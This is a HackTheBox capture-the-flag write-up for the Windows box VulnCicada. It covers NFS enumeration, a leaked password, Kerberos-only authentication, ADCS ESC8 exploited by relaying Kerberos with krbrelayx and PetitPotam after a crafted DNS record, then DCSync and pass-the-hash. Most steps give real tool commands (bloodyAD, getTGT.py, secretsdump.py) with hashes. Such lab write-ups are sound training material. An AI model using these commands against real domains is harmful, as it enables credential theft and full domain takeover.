---
title: HTB - VulnCicada
date: 2026-11-28
tags:
  - nfs
  - kerberos
  - adcs
  - esc8
  - krbrelayx
  - petitpotam
  - dcsync
  - pass-the-hash
  - bloodhound
categories:
  - HackTheBox
os: Windows
difficulty: Medium
description: "HTB VulnCicada (Medium). An NFS export leaks user profiles, and in one of them a photo of a sticky note hands me Rosie.Powell's password. NTLM is off so I forge a Kerberos TGT to authenticate. Certipy flags the CA as ESC8, but with NTLM disabled I relay Kerberos over SMB with krbrelayx + PetitPotam to enroll a certificate as the DC machine account. From the DC account I DCSync the domain, pass-the-hash as Administrator, and own the box."
---

<p style="text-align:center">
  <img src="featured.png" alt="VulnCicada box" width="250">
</p>

<p>
  <img src="https://img.shields.io/badge/Platform-HackTheBox-9FEF00?style=flat&logo=hackthebox&logoColor=black" alt="Platform">
  <img src="https://img.shields.io/badge/OS-Windows-0078D6?style=flat&logo=windows&logoColor=white" alt="OS">
  <img src="https://img.shields.io/badge/Difficulty-Medium-orange?style=flat" alt="Difficulty">
</p>

> **TL;DR** - NFS has a world-readable `/profiles` export, and inside Rosie.Powell's folder there's a photo of a sticky note with her password. NTLM is disabled on the domain, so instead of a normal login I forge a Kerberos TGT with `getTGT.py` and authenticate with tickets. Certipy marks the CA as vulnerable to ESC8, but the usual relay needs NTLM, which is off. So I follow the Synacktiv krbrelayx technique: add a DNS record pointing at my box, coerce the DC with PetitPotam, and relay its Kerberos auth over SMB to the ADCS web enrollment to get a certificate for the DC machine account. With the DC account I request its TGT, DCSync the domain for the Administrator hash, pass-the-hash in, and grab both flags.

---

## Recon

Started with the usual full scan on the host.

```bash
nmap -sV -sC -p- 10.129.234.48 -oN nmap/vulncicada
```

![](Images/VulnCicada-nmap1.png)
![](Images/VulnCicada-nmap2.png)

Looking at the ports, the web server is just the default IIS banner so I didn't expect anything from it and skipped it for now. The one that caught my eye was `2049`, NFS. Before touching it I dropped `cicada.vl` into my `/etc/hosts`.

```bash
showmount -e cicada.vl
```

![](Images/VulnCicada-nfsshowmount.png)

`/profiles` is exported to everyone, so let's mount it and look inside.

![](Images/VulnCicada-mounted.png)

Mounted on my machine, now let's inspect it.

![](Images/VulnCicada-insidemount.png)

Inside were folders for what look like the domain users, so first thing I did was scrape each name into a `users.txt`. Most folders were empty. The Administrator folder had a photo but nothing useful in it, and `Rosie.Powell` had a picture too.

![](Images/VulnCicada-password.png)

Someone took a photo of a sticky note, and the password is sitting right there. My bet was that it belongs to Rosie.

## Foothold (Kerberos-only auth)

I tried to validate `Rosie.Powell` over SMB with that password, and it failed.

![](Images/VulnCicada-failnxc.png)

The domain isn't accepting NTLM, it only wants Kerberos tickets. So if the password is good, I should be able to forge a TGT with it.

```bash
getTGT.py cicada.vl/Rosie.Powell:Cicada123
```

![](Images/VulnCicada-gettgt.png)

Got the ticket and exported it. Now let's check if it's valid.

![](Images/VulnCicada-nxcvalid.png)

Valid, so `rosie.powell:Cicada123` is a real credential. Let's see what she can touch.

```bash
nxc smb cicada.vl -k --shares
```

![](Images/VulnCicada-nxcshares.png)

On top of the default shares there are some less usual ones, including `CertEnroll`, which screams ADCS (and `profiles` is the same share I already hit over NFS). A CA in the environment plus a valid domain user is a good sign, so I pointed Certipy at it.

## ADCS ESC8 over Kerberos (krbrelayx)

```bash
certipy find -k -no-pass -target DC-JPQ225.cicada.vl -dc-ip 10.129.106.107 -vulnerable -stdout
```

![](Images/VulnCicada-certipy.png)

The CA is vulnerable to **ESC8**. ESC8 is an NTLM relay to the CA's web enrollment: you coerce a privileged machine to authenticate, relay that auth to the HTTP enrollment endpoint, and it hands you a certificate for that machine. The problem here is the same one from the foothold, NTLM is disabled, so the classic ESC8 relay just doesn't fire.

I spent a while stuck on this before finding this really good Synacktiv writeup on [relaying Kerberos over SMB with krbrelayx](https://www.synacktiv.com/publications/relaying-kerberos-over-smb-using-krbrelayx). That's the missing piece: relay Kerberos instead of NTLM. The trick needs the coerced auth to come to a name the DC will get a Kerberos ticket for, so first I add a DNS record pointing that name at my box.

```bash
bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.10.17.214
```

Then I stand up the rogue relay server pointed at the ADCS web enrollment.

![](Images/VulnCicada-serverrogue.png)

And coerce the DC into authenticating to it with PetitPotam.

![](Images/VulnCicada-petitpotam.png)

The DC authenticates, the relay enrolls a certificate for the DC machine account, and from that certificate I pull the account's NT hash.

![](Images/VulnCicada-hashes.png)

Since the domain is Kerberos-only I can't just pass that hash over SMB, so I request a TGT for the computer account with it instead.

```bash
getTGT.py -hashes :a65952c664e9cf5de60195626edbeee3 cicada.vl/dc-jpq225$ -dc-ip 10.129.106.10
```

```bash
nxc smb 10.129.106.107 -u dc-jpq225 -k -H a65952c664e9cf5de60195626edbeee3
```

![](Images/VulnCicada-validnxc.png)

Valid. I now control the DC's machine account.

## Domain Admin (DCSync -> pass-the-hash)

I'd already run BloodHound as Rosie, so I went to check the path from here to Domain Admin.

![](Images/VulnCicada-bloodhound.png)

A DC's own machine account can replicate the directory, which means DCSync, so the shortest path is just to pull the Administrator hash straight out of the domain with the ticket I have.

```bash
secretsdump.py -k -no-pass cicada.vl/dc-jpq225\$@DC-JPQ225.cicada.vl -just-dc
```

![](Images/VulnCicada-secretsdump.png)

There's the Administrator hash. Now I can pass-the-hash straight into the DC.

![](Images/VulnCicada-inside.png)

And we're in. Both flags live on the DC, so I grabbed them in one go.

![](Images/VulnCicada-bothflags.png)

### user.txt / root.txt

Both flags collected from the DC. Box done.

## Kill chain summary

| Phase | Vector | Result |
|---|---|---|
| Recon | NFS `/profiles` export world-readable | user folders + a photo of Rosie's password |
| Foothold | NTLM off -> forge Kerberos TGT (`getTGT.py`) | valid auth as `rosie.powell` |
| ADCS | ESC8 via krbrelayx + PetitPotam (Kerberos relay) | certificate -> NT hash of the DC machine account |
| Privesc | DC machine account -> DCSync | Administrator hash |
| Root | pass-the-hash as Administrator | user.txt + root.txt |

## Final thoughts

Nice box, and a great one for getting comfortable with Kerberos when NTLM is off the table. The foothold is pure OSINT, a password on a sticky note in a photo, but everything after it is a proper AD chain. The part worth remembering is that ESC8 isn't dead just because NTLM is disabled: swap the relay for krbrelayx, coerce over Kerberos with a DNS record you control, and you're back in business. Once you hold a DC's machine account, DCSync does the rest. Solid Medium.
